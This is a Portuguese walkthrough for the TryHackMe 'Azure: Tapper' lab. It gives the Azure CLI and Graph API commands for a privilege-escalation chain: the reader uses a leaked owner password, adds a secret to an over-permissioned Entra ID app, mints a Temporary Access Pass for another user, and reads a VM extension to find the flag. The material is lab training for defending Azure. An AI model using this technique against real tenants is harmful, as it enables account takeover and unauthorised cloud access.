# Azure: Tapper

Este guia descreve a sequência para resolver a sala [Azure: Tapper](https://tryhackme.com/room/tapper), do módulo Azure Security Challenges em Defending Azure. O objetivo é identificar um aplicativo Entra ID com permissão excessiva, usar uma credencial encontrada no cenário para assumir seu proprietário, gerar uma Temporary Access Pass (TAP) e consultar a extensão de uma VM que contém a flag.

Use somente a conta temporária, o locatário e os recursos fornecidos pelo laboratório. Uma máquina própria com Azure CLI e `jq` conserva o histórico dos comandos; a AttackBox também pode ser usada. O acesso principal é ao portal e às APIs públicas da Microsoft, sem necessidade de conectar-se por SSH à VM privada.

## 1. Implantar o laboratório e enumerar o locatário

Na tarefa 1, abra **Cloud Details**, selecione **Join Lab** e **Deploy Lab**. Aguarde a implantação terminar. Copie o usuário e a **Temporary Access Pass** exibidos pelo laboratório e entre no [portal Azure](https://portal.azure.com/).

Em **All resources**, localize a `VM1` e anote o grupo de recursos. A VM não oferece um IP público para acesso SSH direto. Em **Microsoft Entra ID > Users**, identifique as contas `goo`, `gumby` e `pokey` do locatário. Em **App registrations**, procure o aplicativo chamado `Tapper` com `T` maiúsculo. Confira três pontos:

1. Em **API permissions**, há uma permissão de aplicativo do Microsoft Graph chamada `UserAuthenticationMethod.ReadWrite.All`, com consentimento concedido.
2. Em **Owners**, `gumby` é proprietário do aplicativo.
3. Nas atribuições de função do Azure, `pokey` possui acesso relacionado à `VM1`.

O aplicativo pode ter uma credencial existente, mas o valor de um segredo antigo não é recuperável depois da criação. A conta inicial do laboratório também não consegue acrescentar um segredo ao aplicativo. A senha apresentada no **Lab Scenario** é a pista para alcançar `gumby`.

## 2. Acessar o proprietário e criar um segredo do aplicativo

Entre como `gumby` usando a senha fornecida na descrição da sala. Caso use o Azure CLI, informe a senha no prompt, sem gravá-la no comando ou no histórico:

```bash
az login --username gumby@201618.onmicrosoft.com --allow-no-subscriptions
```

Se o Entra ID exigir autenticação multifator, conclua o método solicitado para essa conta. Depois, confirme o identificador do aplicativo:

```bash
az ad app list --display-name Tapper \
  --query '[].{nome:displayName,appId:appId,id:id}' -o table
```

Use o `appId` do registro `Tapper`. O comando seguinte **acrescenta** uma credencial, preservando as existentes. Guarde o segredo apenas durante o exercício:

```bash
APP_ID='<APP_ID_DO_TAPPER>'
NOME_CRED="tapper-lab-$(date +%s)"
CRED_JSON=$(az ad app credential reset \
  --id "$APP_ID" --append --display-name "$NOME_CRED" -o json)
SEGREDO=$(printf '%s' "$CRED_JSON" | jq -r '.password')
KEY_ID=$(az ad app credential list --id "$APP_ID" -o json \
  | jq -r --arg nome "$NOME_CRED" '.[] | select(.displayName == $nome) | .keyId')
```

Confirme que `SEGREDO` e `KEY_ID` não estão vazios. Não salve a saída de `CRED_JSON` em um arquivo do repositório. Se preferir o portal, em **App registrations > Tapper > Certificates & secrets > New client secret**, crie uma nova credencial e copie o valor exibido naquele momento.

## 3. Obter um token do Microsoft Graph e gerar a TAP

Troque o segredo por um token do aplicativo para o Microsoft Graph. O parâmetro `--data-urlencode` preserva caracteres especiais do segredo:

```bash
TENANT='201618.onmicrosoft.com'
TOKEN_JSON=$(curl -fsS -X POST \
  "https://login.microsoftonline.com/$TENANT/oauth2/v2.0/token" \
  --data-urlencode "client_id=$APP_ID" \
  --data-urlencode "client_secret=$SEGREDO" \
  --data-urlencode 'grant_type=client_credentials' \
  --data-urlencode 'scope=https://graph.microsoft.com/.default')
TOKEN=$(printf '%s' "$TOKEN_JSON" | jq -r '.access_token')
test -n "$TOKEN" && test "$TOKEN" != null
```

O token deve carregar a permissão `UserAuthenticationMethod.ReadWrite.All`. A enumeração de todos os usuários por `/users` pode ser negada, pois essa é outra permissão. Os nomes necessários já foram obtidos no portal. Gere uma TAP para `pokey` com validade de uma hora:

```bash
POKEY='pokey@201618.onmicrosoft.com'
TAP_JSON=$(curl -fsS -X POST \
  "https://graph.microsoft.com/v1.0/users/$POKEY/authentication/temporaryAccessPassMethods" \
  -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"lifetimeInMinutes":60,"isUsableOnce":false}')
TAP=$(printf '%s' "$TAP_JSON" | jq -r '.temporaryAccessPass')
TAP_ID=$(printf '%s' "$TAP_JSON" | jq -r '.id')
printf 'TAP de pokey: %s\n' "$TAP"
```

O Graph deve responder com a TAP e seu `id`. Entre no portal como `pokey` usando **Sign-in options > Temporary Access Pass**. Se a política do locatário permitir apenas TAP de uso único, crie outra com `"isUsableOnce":true` e use-a uma vez.

## 4. Consultar a extensão da VM e localizar a flag

Na sessão de `pokey`, abra `VM1` e confirme o grupo de recursos. Use o terminal **CLI/PS** disponível na página do recurso, ou uma sessão Azure CLI autenticada como essa conta, para consultar as extensões:

```bash
GRUPO='<GRUPO_DE_RECURSOS_DA_VM1>'
az vm extension list -g "$GRUPO" --vm-name VM1 \
  --query '[].{nome:name,estado:provisioningState}' -o table

az vm extension show -g "$GRUPO" --vm-name VM1 \
  --name CustomScriptExtension \
  --query 'settings.commandToExecute' -o tsv
```

Inspecione também a configuração completa se a consulta filtrada não mostrar o comando:

```bash
az vm extension show -g "$GRUPO" --vm-name VM1 \
  --name CustomScriptExtension -o json
```

A extensão `CustomScriptExtension` contém um comando que grava um valor em `/tmp/flag.txt`. Leia a flag `THM{...}` diretamente no valor atribuído pelo comando e envie-a na pergunta da tarefa 2. Essa consulta usa o plano de gerenciamento do Azure; não exige executar o script de novo nem acessar a VM por SSH.

## 5. Remover o acesso temporário

Depois de registrar a resposta, remova a TAP criada para `pokey` e a credencial acrescentada ao aplicativo. Faça a chamada Graph **antes** de excluir a credencial usada para obter o token:

```bash
curl -fsS -X DELETE \
  "https://graph.microsoft.com/v1.0/users/$POKEY/authentication/temporaryAccessPassMethods/$TAP_ID" \
  -H "Authorization: Bearer $TOKEN"

az ad app credential delete --id "$APP_ID" --key-id "$KEY_ID"
unset TOKEN TOKEN_JSON SEGREDO CRED_JSON TAP TAP_JSON
```

Confira em **Certificates & secrets** que a credencial com o nome escolhido não aparece mais. Os outros segredos do aplicativo devem permanecer. Termine a instância em **Cloud Details > Leave Lab**.

## Resposta da tarefa 2

Resposta: `THM{...}` (valor exibido no comando da `CustomScriptExtension`)
